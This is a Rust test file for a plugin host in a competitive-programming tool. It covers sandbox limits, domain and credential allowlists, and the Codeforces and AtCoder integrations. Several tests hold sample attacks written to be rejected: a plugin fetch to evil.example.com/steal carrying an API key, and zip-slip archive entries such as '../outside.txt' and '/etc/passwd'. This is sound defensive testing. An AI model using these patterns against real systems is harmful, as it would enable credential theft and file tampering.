use std::collections::BTreeMap;
use std::io::{Cursor, Write};
use std::sync::Arc;
use std::time::Duration;

use base64::Engine;

use crate::archive::{extract_zip_safe, sha256_hex};
use crate::credentials::{CredentialStore, MemoryCredentialStore};
use crate::dx::{ScaffoldKind, init_plugin_scaffold, test_plugin_dir};
use crate::error::{PluginError, Result};
use crate::http::{HttpRequest, HttpResponse, MockHttpClient};
use crate::kv::KvStore;
use crate::manager::{PluginManager, PluginOrigin};
use crate::manifest::{
    CommandContext, DifficultyKind, PluginCapability, PluginManifest, PluginPermissions,
    is_domain_allowed,
};
use crate::oj::{OjContext, OjPluginClient};
use crate::repo_sync::{RepoCatalog, RepoPluginEntry};
use crate::runtime::{HostContext, PluginRuntime, SandboxLimits};
use crate::workspace::{WorkspaceProblemDetail, WorkspaceProblemSummary, WorkspaceReader};

fn make_zip(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf = Cursor::new(Vec::new());
    {
        let mut writer = zip::ZipWriter::new(&mut buf);
        let opts = zip::write::SimpleFileOptions::default()
            .compression_method(zip::CompressionMethod::Deflated);
        for (name, content) in files {
            writer.start_file(*name, opts).unwrap();
            writer.write_all(content).unwrap();
        }
        writer.finish().unwrap();
    }
    buf.into_inner()
}

fn minimal_manifest(id: &str, domains: &[&str], workspace_read: bool) -> PluginManifest {
    PluginManifest {
        id: id.to_string(),
        name: format!("Test {id}"),
        version: "0.1.0".to_string(),
        description: String::new(),
        author: None,
        homepage: None,
        entry: "index.js".to_string(),
        ui_entry: None,
        capabilities: vec![PluginCapability::OjSource],
        permissions: PluginPermissions {
            domains: domains.iter().map(|s| s.to_string()).collect(),
            workspace_read,
            workspace_write: false,
        },
        credentials: Vec::new(),
        tools: Vec::new(),
        commands: Vec::new(),
        importers: Vec::new(),
        exporters: Vec::new(),
        templates: Vec::new(),
        font_dirs: Vec::new(),
        skill_trees: Vec::new(),
        achievement_packs: Vec::new(),
        problem_sheets: Vec::new(),
        nav_packs: Vec::new(),
        declarative_feeds: Vec::new(),
        info_feeds: Vec::new(),
        board_sources: Vec::new(),
        knowledge_packs: Vec::new(),
        nav_dynamic: None,
        difficulty: None,
        rating: None,
        oj: None,
    }
}

fn ok_json(body: &str) -> Result<HttpResponse> {
    Ok(HttpResponse {
        status: 200,
        headers: BTreeMap::from([("content-type".to_string(), "application/json".to_string())]),
        body: body.to_string(),
        body_base64: None,
    })
}

struct MockWorkspace {
    problems: Vec<WorkspaceProblemDetail>,
}

impl WorkspaceReader for MockWorkspace {
    fn list_problems(&self) -> Result<Vec<WorkspaceProblemSummary>> {
        Ok(self
            .problems
            .iter()
            .map(|p| WorkspaceProblemSummary {
                id: p.id.clone(),
                title: p.title.clone(),
                tags: p.tags.clone(),
                difficulty: p.difficulty,
                time_limit: p.time_limit.clone(),
                memory_limit: p.memory_limit.clone(),
                sample_count: p.samples.len(),
                has_editorial: p.editorial_md.is_some(),
            })
            .collect())
    }

    fn get_problem(&self, id: &str) -> Result<Option<WorkspaceProblemDetail>> {
        Ok(self.problems.iter().find(|p| p.id == id).cloned())
    }
}

#[test]
fn manifest_all_capabilities_and_permission_summary() {
    let toml_src = r#"
id = "full-featured"
name = "Full Featured Plugin"
version = "1.2.3"
description = "Tests all 5 capabilities and credentials"
entry = "index.js"
ui_entry = "ui.js"
capabilities = ["oj_source", "tool", "commands", "importer", "exporter", "credentials"]

[permissions]
domains = ["api.example.com", "*.sub.example.org"]
workspace_read = true

[[credentials]]
key = "api_token"
label = "API Token"
secret = true
required = true

[[tools]]
id = "calc"
name = "Calculator"

[[tools.inputs]]
name = "expr"
label = "Expression"
kind = "string"
required = true

[[commands]]
id = "open-calc"
title = "Open Calculator"
context = "problem"

[[importers]]
id = "fps"
name = "FPS XML"
extensions = [".xml"]

[[exporters]]
id = "domjudge"
name = "DOMjudge Package"
extension = ".zip"
"#;
    let m = PluginManifest::from_toml_str(toml_src).unwrap();
    assert_eq!(m.capabilities.len(), 6);
    assert!(m.has_capability(PluginCapability::OjSource));
    assert!(m.has_capability(PluginCapability::Tool));
    assert!(m.has_capability(PluginCapability::Commands));
    assert!(m.has_capability(PluginCapability::Importer));
    assert!(m.has_capability(PluginCapability::Exporter));
    assert!(m.has_capability(PluginCapability::Credentials));
    assert_eq!(m.commands[0].context, CommandContext::Problem);

    let summary = m.permission_summary();
    assert_eq!(summary.plugin_id, "full-featured");
    assert_eq!(
        summary.domains,
        vec!["api.example.com", "*.sub.example.org"]
    );
    assert_eq!(summary.credentials, vec!["api_token"]);
    assert!(summary.workspace_read);
    assert!(m.requires_trust());

    // Domain matching edge cases
    assert!(is_domain_allowed(&m.permissions.domains, "API.EXAMPLE.COM"));
    assert!(is_domain_allowed(
        &m.permissions.domains,
        "a.sub.example.org"
    ));
    assert!(!is_domain_allowed(
        &m.permissions.domains,
        "sub.example.org"
    ));
    assert!(!is_domain_allowed(
        &m.permissions.domains,
        "evil-example.com"
    ));

    // Reject path escape in entry
    let bad = r#"
id = "bad"
name = "Bad"
version = "1.0.0"
entry = "../escape.js"
"#;
    assert!(matches!(
        PluginManifest::from_toml_str(bad),
        Err(PluginError::ManifestInvalid(_))
    ));
}

#[test]
fn sandbox_enforces_timeout() {
    let manifest = minimal_manifest("looper", &[], false);
    let host_ctx = HostContext {
        manifest,
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits {
            timeout: Duration::from_millis(80),
            memory_limit_bytes: 16 * 1024 * 1024,
        },
    };
    let src = r#"
        module.exports = {
            spin() {
                while (true) {}
            }
        };
    "#;
    let err = PluginRuntime::call_function(src, "spin", &[], &host_ctx).unwrap_err();
    assert!(matches!(err, PluginError::Timeout { .. }), "got: {err:?}");
    assert_eq!(err.code(), "TIMEOUT");
}

#[test]
fn sandbox_enforces_memory_limit() {
    let manifest = minimal_manifest("oom", &[], false);
    let host_ctx = HostContext {
        manifest,
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits {
            timeout: Duration::from_secs(5),
            memory_limit_bytes: 2 * 1024 * 1024,
        },
    };
    let src = r#"
        module.exports = {
            blowUp() {
                const chunks = [];
                for (let i = 0; i < 1000; i++) {
                    chunks.push("x".repeat(1024 * 128));
                }
                return chunks.length;
            }
        };
    "#;
    let err = PluginRuntime::call_function(src, "blowUp", &[], &host_ctx).unwrap_err();
    assert!(
        matches!(err, PluginError::MemoryLimit { .. }),
        "expected MemoryLimit, got: {err:?}"
    );
    assert_eq!(err.code(), "MEMORY_LIMIT");

    // Tight small-chunk growth (can leave too little headroom for QuickJS to allocate an Error
    // object, causing it to throw JS_NULL) must still classify as MemoryLimit.
    let tight_src = r#"
        module.exports = {
            blowUpTight() {
                const chunks = [];
                for (let i = 0; i < 10000; i++) {
                    chunks.push("y".repeat(512));
                }
                return chunks.length;
            }
        };
    "#;
    let err = PluginRuntime::call_function(tight_src, "blowUpTight", &[], &host_ctx).unwrap_err();
    assert!(
        matches!(err, PluginError::MemoryLimit { .. }),
        "expected MemoryLimit on tight OOM, got: {err:?}"
    );

    // Explicit `throw null;` must remain a JsError and never false-positive as MemoryLimit.
    let throw_null_src = r#"
        module.exports = {
            throwNull() {
                throw null;
            }
        };
    "#;
    let err =
        PluginRuntime::call_function(throw_null_src, "throwNull", &[], &host_ctx).unwrap_err();
    assert!(
        matches!(err, PluginError::JsError(_)),
        "expected JsError on explicit throw null, got: {err:?}"
    );
}

#[test]
fn sandbox_domain_whitelist_blocks_unauthorized_host_and_protects_credentials() {
    let mock_http = Arc::new(MockHttpClient::new(|req: &HttpRequest| {
        ok_json(&serde_json::json!({ "seen_auth": req.headers.get("Authorization") }).to_string())
    }));
    let creds = Arc::new(MemoryCredentialStore::new());
    creds.set("scoped", "api_key", "super-secret").unwrap();

    let mut manifest = minimal_manifest("scoped", &["allowed.example.com"], false);
    manifest
        .credentials
        .push(crate::manifest::CredentialFieldSpec {
            key: "api_key".into(),
            label: "API Key".into(),
            description: None,
            secret: true,
            required: false,
            placeholder: None,
        });
    let host_ctx = HostContext {
        manifest,
        http_client: mock_http.clone(),
        credentials: creds.clone(),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };

    let src = r#"
        module.exports = {
            callEvil() {
                return host.http.fetch({
                    url: "https://evil.example.com/steal",
                    credentialHeader: { header: "Authorization", key: "api_key", prefix: "Bearer " }
                });
            },
            callAllowed() {
                const res = host.http.fetch({
                    url: "https://allowed.example.com/data",
                    credentialHeader: { header: "Authorization", key: "api_key", prefix: "Bearer " }
                });
                return {
                    body: JSON.parse(res.body),
                    cred: host.credentials.get("api_key"),
                    hasFs: typeof fs !== "undefined",
                    hasProcess: typeof process !== "undefined",
                };
            }
        };
    "#;

    // Unauthorized domain must fail with DOMAIN_NOT_ALLOWED and never hit network
    let err = PluginRuntime::call_function(src, "callEvil", &[], &host_ctx).unwrap_err();
    assert!(
        matches!(err, PluginError::DomainNotAllowed { ref host, .. } if host == "evil.example.com"),
        "got: {err:?}"
    );
    assert_eq!(err.code(), "DOMAIN_NOT_ALLOWED");
    assert!(mock_http.recorded_requests().is_empty());

    // Whitelisted domain succeeds and receives credential header
    let ok = PluginRuntime::call_function(src, "callAllowed", &[], &host_ctx).unwrap();
    assert_eq!(ok.value["body"]["seen_auth"], "Bearer super-secret");
    assert_eq!(ok.value["cred"], "super-secret");
    assert_eq!(ok.value["hasFs"], false);
    assert_eq!(ok.value["hasProcess"], false);
}

#[test]
fn sandbox_credentials_allowlist_blocks_undeclared_keys() {
    let mock_http = Arc::new(MockHttpClient::new(|req: &HttpRequest| {
        ok_json(&serde_json::json!({ "seen_auth": req.headers.get("Authorization") }).to_string())
    }));
    let creds = Arc::new(MemoryCredentialStore::new());
    creds.set("no-creds", "api_secret", "top-secret").unwrap();
    creds.set("no-creds", "declared_key", "ok-secret").unwrap();

    // 1. Empty manifest.credentials blocks host.credentials.get, structured, and map credentialHeader.
    let manifest = minimal_manifest("no-creds", &["allowed.example.com"], false);
    let host_ctx = HostContext {
        manifest,
        http_client: mock_http.clone(),
        credentials: creds.clone(),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let src = r#"
        module.exports = {
            getDirect() {
                return host.credentials.get("api_secret");
            },
            fetchStructured() {
                return host.http.fetch({
                    url: "https://allowed.example.com/data",
                    credentialHeader: { header: "Authorization", key: "api_secret", prefix: "Bearer " }
                });
            },
            fetchMap() {
                return host.http.fetch({
                    url: "https://allowed.example.com/data",
                    credentialHeader: { "X-Api-Key": "api_secret" }
                });
            },
            fetchMapPartial() {
                return host.http.fetch({
                    url: "https://allowed.example.com/data",
                    credentialHeader: { "X-Ok": "declared_key", "X-Bad": "api_secret" }
                });
            },
            fetchBlockedDomainFirst() {
                return host.http.fetch({
                    url: "https://blocked.example.com/data",
                    credentialHeader: { header: "Authorization", key: "api_secret" }
                });
            }
        };
    "#;

    for fn_name in ["getDirect", "fetchStructured", "fetchMap"] {
        let err = PluginRuntime::call_function(src, fn_name, &[], &host_ctx).unwrap_err();
        assert!(
            matches!(err, PluginError::PermissionDenied { .. }),
            "{fn_name} expected PermissionDenied, got: {err:?}"
        );
        assert_eq!(err.code(), "PERMISSION_DENIED");
    }
    assert!(
        mock_http.recorded_requests().is_empty(),
        "undeclared credentials must never trigger outbound HTTP requests"
    );

    // Domain allowlist check must run before credential allowlist check.
    let domain_err =
        PluginRuntime::call_function(src, "fetchBlockedDomainFirst", &[], &host_ctx).unwrap_err();
    assert!(
        matches!(domain_err, PluginError::DomainNotAllowed { ref host, .. } if host == "blocked.example.com"),
        "expected DomainNotAllowed before PermissionDenied, got: {domain_err:?}"
    );

    // Map with one declared key and one undeclared key must still fail with PermissionDenied and 0 requests.
    let mut partial_manifest = minimal_manifest("no-creds", &["allowed.example.com"], false);
    partial_manifest
        .credentials
        .push(crate::manifest::CredentialFieldSpec {
            key: "declared_key".into(),
            label: "Declared".into(),
            description: None,
            secret: true,
            required: false,
            placeholder: None,
        });
    let partial_ctx = HostContext {
        manifest: partial_manifest,
        http_client: mock_http.clone(),
        credentials: creds,
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let partial_err =
        PluginRuntime::call_function(src, "fetchMapPartial", &[], &partial_ctx).unwrap_err();
    assert!(
        matches!(partial_err, PluginError::PermissionDenied { .. }),
        "expected PermissionDenied for partial map, got: {partial_err:?}"
    );
    assert!(mock_http.recorded_requests().is_empty());
}

#[test]
fn sandbox_workspace_read_gating() {
    let ws = Arc::new(MockWorkspace {
        problems: vec![WorkspaceProblemDetail {
            id: "cf-1999a".into(),
            title: "A+B Again?".into(),
            tags: vec!["math".into()],
            difficulty: Some(xcpc_domain::Difficulty::VeryEasy),
            time_limit: None,
            memory_limit: None,
            source: Vec::new(),
            samples: Vec::new(),
            statement_md: Some("Compute sum of digits.".into()),
            editorial_md: None,
        }],
    });
    let src = r#"
        module.exports = {
            readAll() {
                const list = host.workspace.listProblems();
                const detail = host.workspace.getProblem("cf-1999a");
                return { list, detail };
            }
        };
    "#;

    // Denied when manifest.permissions.workspace_read == false
    let denied_ctx = HostContext {
        manifest: minimal_manifest("no-ws", &[], false),
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: Some(ws.clone()),
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let err = PluginRuntime::call_function(src, "readAll", &[], &denied_ctx).unwrap_err();
    assert!(
        matches!(err, PluginError::PermissionDenied { .. }),
        "got: {err:?}"
    );
    assert_eq!(err.code(), "PERMISSION_DENIED");

    // Allowed when manifest.permissions.workspace_read == true
    let allowed_ctx = HostContext {
        manifest: minimal_manifest("with-ws", &[], true),
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: Some(ws),
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let ok = PluginRuntime::call_function(src, "readAll", &[], &allowed_ctx).unwrap();
    assert_eq!(ok.value["list"].as_array().unwrap().len(), 1);
    assert_eq!(ok.value["detail"]["title"], "A+B Again?");
}

#[test]
fn host_kv_render_html_log_and_async_promise() {
    let dir = tempfile::tempdir().unwrap();
    let kv = Arc::new(KvStore::open(dir.path(), "demo").unwrap());
    let host_ctx = HostContext {
        manifest: minimal_manifest("demo", &[], false),
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: kv.clone(),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };

    let src = r##"
        module.exports = {
            async run() {
                host.log("info", "starting");
                host.kv.set("cursor", 42);
                const c = host.kv.get("cursor");
                const nodes = host.html.select("<div><a href='/p/1'>Hello</a></div>", "a");
                const pngB64 = host.render.svgToPng(
                    '<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"><rect width="16" height="16" fill="#000"/></svg>',
                    1
                );
                return { cursor: c, linkText: nodes[0].text, linkHref: nodes[0].attrs.href, pngB64 };
            }
        };
    "##;

    let res = PluginRuntime::call_function(src, "run", &[], &host_ctx).unwrap();
    assert_eq!(res.value["cursor"], 42);
    assert_eq!(res.value["linkText"], "Hello");
    assert_eq!(res.value["linkHref"], "/p/1");
    assert_eq!(res.logs.len(), 1);
    assert_eq!(res.logs[0].level, "info");
    assert_eq!(res.logs[0].message, "starting");

    let png_bytes = base64::engine::general_purpose::STANDARD
        .decode(res.value["pngB64"].as_str().unwrap())
        .unwrap();
    assert_eq!(&png_bytes[..8], b"\x89PNG\r\n\x1a\n");

    // Verify atomic persistence on disk
    let reopened = KvStore::open(dir.path(), "demo").unwrap();
    assert_eq!(reopened.get("cursor").unwrap(), Some(serde_json::json!(42)));
}

#[test]
fn zip_slip_attack_is_rejected() {
    let tmp = tempfile::tempdir().unwrap();
    let malicious_zip = make_zip(&[("../outside.txt", b"pwned")]);
    let err = extract_zip_safe(&malicious_zip, tmp.path()).unwrap_err();
    assert!(matches!(err, PluginError::ZipSlip(_)), "got: {err:?}");
    assert_eq!(err.code(), "ZIP_SLIP");

    let abs_zip = make_zip(&[("/etc/passwd", b"nope")]);
    let err2 = extract_zip_safe(&abs_zip, tmp.path()).unwrap_err();
    assert!(matches!(err2, PluginError::ZipSlip(_)), "got: {err2:?}");

    let backslash_zip = make_zip(&[(r"..\..\evil.js", b"nope")]);
    let err3 = extract_zip_safe(&backslash_zip, tmp.path()).unwrap_err();
    assert!(matches!(err3, PluginError::ZipSlip(_)), "got: {err3:?}");
}

#[test]
fn builtin_codeforces_end_to_end() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());
    let loaded = mgr.load_plugin("codeforces").unwrap();
    assert_eq!(loaded.info.origin, PluginOrigin::Builtin);

    let mock_http = Arc::new(MockHttpClient::new(|req: &HttpRequest| {
        if req.url.contains("/api/user.info") {
            ok_json(
                r#"{
                    "status": "OK",
                    "result": [{
                        "handle": "tourist",
                        "rating": 3800,
                        "maxRating": 4009,
                        "rank": "legendary grandmaster"
                    }]
                }"#,
            )
        } else if req.url.contains("/api/user.rating") {
            ok_json(
                r#"{
                    "status": "OK",
                    "result": [{
                        "contestId": 1999,
                        "contestName": "Codeforces Round 964 (Div. 4)",
                        "rank": 1,
                        "oldRating": 3750,
                        "newRating": 3800,
                        "ratingUpdateTimeSeconds": 1722960000
                    }]
                }"#,
            )
        } else if req.url.contains("/api/user.status") {
            ok_json(
                r#"{
                    "status": "OK",
                    "result": [
                        {
                            "id": 2002,
                            "creationTimeSeconds": 1722961200,
                            "programmingLanguage": "C++20 (GCC 13-64)",
                            "verdict": "OK",
                            "problem": {
                                "contestId": 1999,
                                "index": "A",
                                "name": "A+B Again?",
                                "rating": 800,
                                "tags": ["implementation", "math"]
                            }
                        },
                        {
                            "id": 2001,
                            "creationTimeSeconds": 1722961000,
                            "programmingLanguage": "C++20 (GCC 13-64)",
                            "verdict": "WRONG_ANSWER",
                            "problem": {
                                "contestId": 1999,
                                "index": "B",
                                "name": "Card Game",
                                "rating": 1000,
                                "tags": ["games"]
                            }
                        }
                    ]
                }"#,
            )
        } else if req.url.contains("/api/contest.list") {
            ok_json(
                r#"{
                    "status": "OK",
                    "result": [
                        {
                            "id": 2050,
                            "name": "Codeforces Round 990",
                            "type": "CF",
                            "phase": "BEFORE",
                            "durationSeconds": 7200,
                            "startTimeSeconds": 1735000000
                        },
                        {
                            "id": 1900,
                            "name": "Old Round",
                            "type": "CF",
                            "phase": "FINISHED",
                            "durationSeconds": 7200,
                            "startTimeSeconds": 1700000000
                        }
                    ]
                }"#,
            )
        } else {
            panic!("unexpected url: {}", req.url);
        }
    }));

    let host_ctx = HostContext {
        manifest: loaded.info.manifest.clone(),
        http_client: mock_http,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let client = OjPluginClient::new(&loaded.entry_source, &host_ctx);
    let oj_ctx = OjContext {
        handle: "tourist".into(),
    };

    let v = client.verify(&oj_ctx).unwrap();
    assert!(v.ok);
    assert_eq!(v.handle.as_deref(), Some("tourist"));

    let acct = client.sync_account(&oj_ctx).unwrap();
    assert_eq!(acct.rating, Some(3800));
    assert_eq!(acct.max_rating, Some(4009));
    assert_eq!(acct.rating_history.len(), 1);
    assert_eq!(acct.rating_history[0].contest_id, "1999");

    // Initial submission sync
    let batch1 = client.sync_submissions(&oj_ctx, None).unwrap();
    assert_eq!(batch1.submissions.len(), 2);
    assert_eq!(batch1.submissions[0].verdict, "AC");
    assert_eq!(batch1.submissions[0].problem_key, "1999A");
    assert_eq!(batch1.submissions[1].verdict, "WA");
    assert_eq!(batch1.next_cursor.as_deref(), Some("2002"));

    // Incremental sync with cursor "2001" only returns submission 2002
    let batch2 = client.sync_submissions(&oj_ctx, Some("2001")).unwrap();
    assert_eq!(batch2.submissions.len(), 1);
    assert_eq!(batch2.submissions[0].submission_id, "2002");

    let contests = client.fetch_contests(&oj_ctx).unwrap();
    assert_eq!(contests.len(), 1);
    assert_eq!(contests[0].contest_id, "2050");

    assert!(!client.supports("normalizeRating").unwrap());

    let p1 = client
        .parse_problem_url("https://codeforces.com/problemset/problem/1999/A")
        .unwrap()
        .unwrap();
    assert_eq!(p1.problem_id, "1999A");
    let p2 = client
        .parse_problem_url("https://codeforces.com/contest/1999/problem/B")
        .unwrap()
        .unwrap();
    assert_eq!(p2.problem_id, "1999B");
    let p3 = client
        .parse_problem_url("https://codeforces.com/gym/100001/problem/C")
        .unwrap()
        .unwrap();
    assert_eq!(p3.problem_id, "100001C");
    assert!(
        client
            .parse_problem_url("https://atcoder.jp/contests/abc350/tasks/abc350_a")
            .unwrap()
            .is_none()
    );
}

#[test]
fn builtin_atcoder_end_to_end() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());
    let loaded = mgr.load_plugin("atcoder").unwrap();
    assert_eq!(loaded.info.origin, PluginOrigin::Builtin);

    let mock_http = Arc::new(MockHttpClient::new(|req: &HttpRequest| {
        if req.url.contains("atcoder.jp/users/chokudai/history/json") {
            ok_json(
                r#"[
                    {
                        "IsRated": true,
                        "Place": 10,
                        "OldRating": 2700,
                        "NewRating": 2850,
                        "ContestName": "AtCoder Beginner Contest 350",
                        "ContestScreenName": "abc350.contest.atcoder.jp",
                        "EndTime": "2024-04-20T22:40:00+09:00",
                        "ContestType": 0
                    },
                    {
                        "IsRated": true,
                        "Place": 1,
                        "OldRating": 2000,
                        "NewRating": 2200,
                        "ContestName": "AtCoder Heuristic Contest 032",
                        "ContestScreenName": "ahc032.contest.atcoder.jp",
                        "EndTime": "2024-04-21T22:40:00+09:00",
                        "ContestType": 1
                    }
                ]"#,
            )
        } else if req
            .url
            .contains("kenkoooo.com/atcoder/atcoder-api/v3/user/submissions")
        {
            ok_json(
                r#"[
                    {
                        "id": 50001,
                        "epoch_second": 1713615000,
                        "problem_id": "abc350_d",
                        "contest_id": "abc350",
                        "user_id": "chokudai",
                        "language": "C++ 20 (gcc 12.2)",
                        "result": "AC"
                    }
                ]"#,
            )
        } else if req
            .url
            .contains("kenkoooo.com/atcoder/resources/problems.json")
        {
            ok_json(
                r#"[
                    {
                        "id": "abc350_d",
                        "contest_id": "abc350",
                        "problem_index": "D",
                        "name": "New Friends",
                        "title": "D. New Friends"
                    }
                ]"#,
            )
        } else if req
            .url
            .contains("kenkoooo.com/atcoder/resources/problem-models.json")
        {
            ok_json(r#"{ "abc350_d": { "difficulty": 1200 } }"#)
        } else if req.url == "https://atcoder.jp/contests/" {
            Ok(HttpResponse {
                status: 200,
                headers: BTreeMap::new(),
                body: r##"
                    <html><body>
                      <div id="contest-table-upcoming">
                        <table><tbody>
                          <tr>
                            <td><a href="#">2026-12-01 21:00:00+0900</a></td>
                            <td><a href="/contests/abc400">AtCoder Beginner Contest 400</a></td>
                            <td>01:40</td>
                          </tr>
                        </tbody></table>
                      </div>
                    </body></html>
                "##
                .to_string(),
                body_base64: None,
            })
        } else {
            panic!("unexpected url: {}", req.url);
        }
    }));

    let host_ctx = HostContext {
        manifest: loaded.info.manifest.clone(),
        http_client: mock_http,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let client = OjPluginClient::new(&loaded.entry_source, &host_ctx);
    let oj_ctx = OjContext {
        handle: "chokudai".into(),
    };

    assert!(client.verify(&oj_ctx).unwrap().ok);

    // Heuristic contest (ContestType == 1 / ahc032) must be excluded!
    let acct = client.sync_account(&oj_ctx).unwrap();
    assert_eq!(acct.rating, Some(2850));
    assert_eq!(acct.max_rating, Some(2850));
    assert_eq!(acct.rank.as_deref(), Some("red"));
    assert_eq!(acct.rating_history.len(), 1);
    assert_eq!(acct.rating_history[0].contest_id, "abc350");

    let batch = client.sync_submissions(&oj_ctx, None).unwrap();
    assert_eq!(batch.submissions.len(), 1);
    assert_eq!(batch.submissions[0].problem_key, "abc350_d");
    assert_eq!(batch.submissions[0].problem_title, "D. New Friends");
    assert_eq!(batch.submissions[0].raw_rating, Some(1200.0));
    assert_eq!(batch.submissions[0].normalized_rating, None);
    assert_eq!(batch.next_cursor.as_deref(), Some("1713615000"));

    let contests = client.fetch_contests(&oj_ctx).unwrap();
    assert_eq!(contests.len(), 1);
    assert_eq!(contests[0].contest_id, "abc400");
    assert_eq!(contests[0].duration_sec, 6000);

    assert!(!client.supports("normalizeRating").unwrap());

    let parsed = client
        .parse_problem_url("https://atcoder.jp/contests/abc350/tasks/abc350_d")
        .unwrap()
        .unwrap();
    assert_eq!(parsed.platform, "atcoder");
    assert_eq!(parsed.contest_id.as_deref(), Some("abc350"));
    assert_eq!(parsed.problem_id, "abc350_d");
    assert_eq!(parsed.problem_index.as_deref(), Some("D"));
}

#[test]
fn manifest_difficulty_rating_tiers_and_oj_metadata() {
    // 1. Builtin Codeforces & AtCoder manifests have native [difficulty] and effective [rating].
    let cf = PluginManifest::from_toml_str(include_str!("../plugins/codeforces/manifest.toml"))
        .expect("codeforces manifest should parse");
    let cf_diff = cf.difficulty.as_ref().expect("cf difficulty");
    assert_eq!(cf_diff.kind, DifficultyKind::Rating);
    assert_eq!(cf_diff.tiers.len(), 7);
    assert_eq!(cf_diff.match_tier(-100).unwrap().color, "#808080");
    assert_eq!(cf_diff.match_tier(1199).unwrap().color, "#808080");
    assert_eq!(cf_diff.match_tier(1200).unwrap().color, "#008000");
    assert_eq!(cf_diff.match_tier(1900).unwrap().color, "#aa00aa");
    assert_eq!(cf_diff.match_tier(3200).unwrap().color, "#ff0000");
    let cf_rating = cf
        .effective_rating_spec()
        .expect("cf should inherit rating from difficulty");
    assert_eq!(cf_rating.tiers.len(), 7);
    assert_eq!(cf.oj.as_ref().unwrap().slug_prefix.as_deref(), Some("cf"));

    let ac = PluginManifest::from_toml_str(include_str!("../plugins/atcoder/manifest.toml"))
        .expect("atcoder manifest should parse");
    let ac_diff = ac.difficulty.as_ref().expect("atcoder difficulty");
    assert_eq!(ac_diff.kind, DifficultyKind::Rating);
    assert_eq!(ac_diff.tiers.len(), 8);
    assert_eq!(ac_diff.match_tier(-50).unwrap().color, "#808080");
    assert_eq!(ac_diff.match_tier(400).unwrap().color, "#804000");
    assert_eq!(ac_diff.match_tier(2000).unwrap().color, "#c0c000");
    assert_eq!(ac_diff.match_tier(2800).unwrap().color, "#ff0000");
    assert_eq!(ac.effective_rating_spec().unwrap().tiers.len(), 8);

    // 2. Discrete tiers plugin (e.g. Luogu) does NOT auto-derive [rating].
    let luogu_toml = r##"
id = "luogu"
name = "洛谷"
version = "1.0.0"
capabilities = ["oj_source"]

[oj]
handle_placeholder = "输入 UID、用户名或主页链接"
slug_prefix = "lg"

[difficulty]
kind = "tiers"

[[difficulty.tiers]]
value = 1
label = "入门"
label_en = "Beginner"
color = "#fe4c61"

[[difficulty.tiers]]
value = 5
label = "提高+/省选-"
label_en = "Medium+/Provincial-"
color = "#3498db"
"##;
    let lg = PluginManifest::from_toml_str(luogu_toml).expect("luogu manifest");
    assert_eq!(lg.difficulty.as_ref().unwrap().kind, DifficultyKind::Tiers);
    assert_eq!(
        lg.difficulty.as_ref().unwrap().match_tier(5).unwrap().label,
        "提高+/省选-"
    );
    assert!(lg.difficulty.as_ref().unwrap().match_tier(99).is_none());
    assert!(lg.effective_rating_spec().is_none());
    let meta = lg.oj_metadata();
    assert_eq!(meta.plugin_id, "luogu");
    assert_eq!(meta.oj.as_ref().unwrap().slug_prefix.as_deref(), Some("lg"));
    assert!(meta.rating.is_none());

    // 3. Tiers + explicit [rating] (e.g. NowCoder).
    let nc_toml = r##"
id = "nowcoder"
name = "牛客竞赛"
version = "1.0.0"
capabilities = ["oj_source"]

[difficulty]
kind = "tiers"

[[difficulty.tiers]]
value = 1
label = "1星"
color = "#808080"

[rating]
[[rating.tiers]]
min = 0
label = "灰"
color = "#808080"

[[rating.tiers]]
min = 1200
label = "绿"
color = "#008000"
"##;
    let nc = PluginManifest::from_toml_str(nc_toml).expect("nowcoder manifest");
    let nc_rating = nc.effective_rating_spec().expect("explicit rating");
    assert_eq!(nc_rating.match_tier(1500).unwrap().color, "#008000");

    // 4. Validation rejects invalid manifests.
    let bad_tiers_no_value = r##"
id = "bad"
name = "Bad"
version = "0.1.0"
[difficulty]
kind = "tiers"
[[difficulty.tiers]]
label = "One"
color = "#ffffff"
"##;
    assert!(PluginManifest::from_toml_str(bad_tiers_no_value).is_err());

    let bad_rating_unsorted = r##"
id = "bad2"
name = "Bad2"
version = "0.1.0"
[difficulty]
kind = "rating"
[[difficulty.tiers]]
min = 1200
label = "A"
color = "#ffffff"
[[difficulty.tiers]]
min = 1000
label = "B"
color = "#000000"
"##;
    assert!(PluginManifest::from_toml_str(bad_rating_unsorted).is_err());

    let bad_color = r##"
id = "bad3"
name = "Bad3"
version = "0.1.0"
[difficulty]
kind = "rating"
[[difficulty.tiers]]
min = 0
label = "A"
color = "red"
"##;
    assert!(PluginManifest::from_toml_str(bad_color).is_err());
}

#[test]
fn lightweight_oj_plugin_sync_summary() {
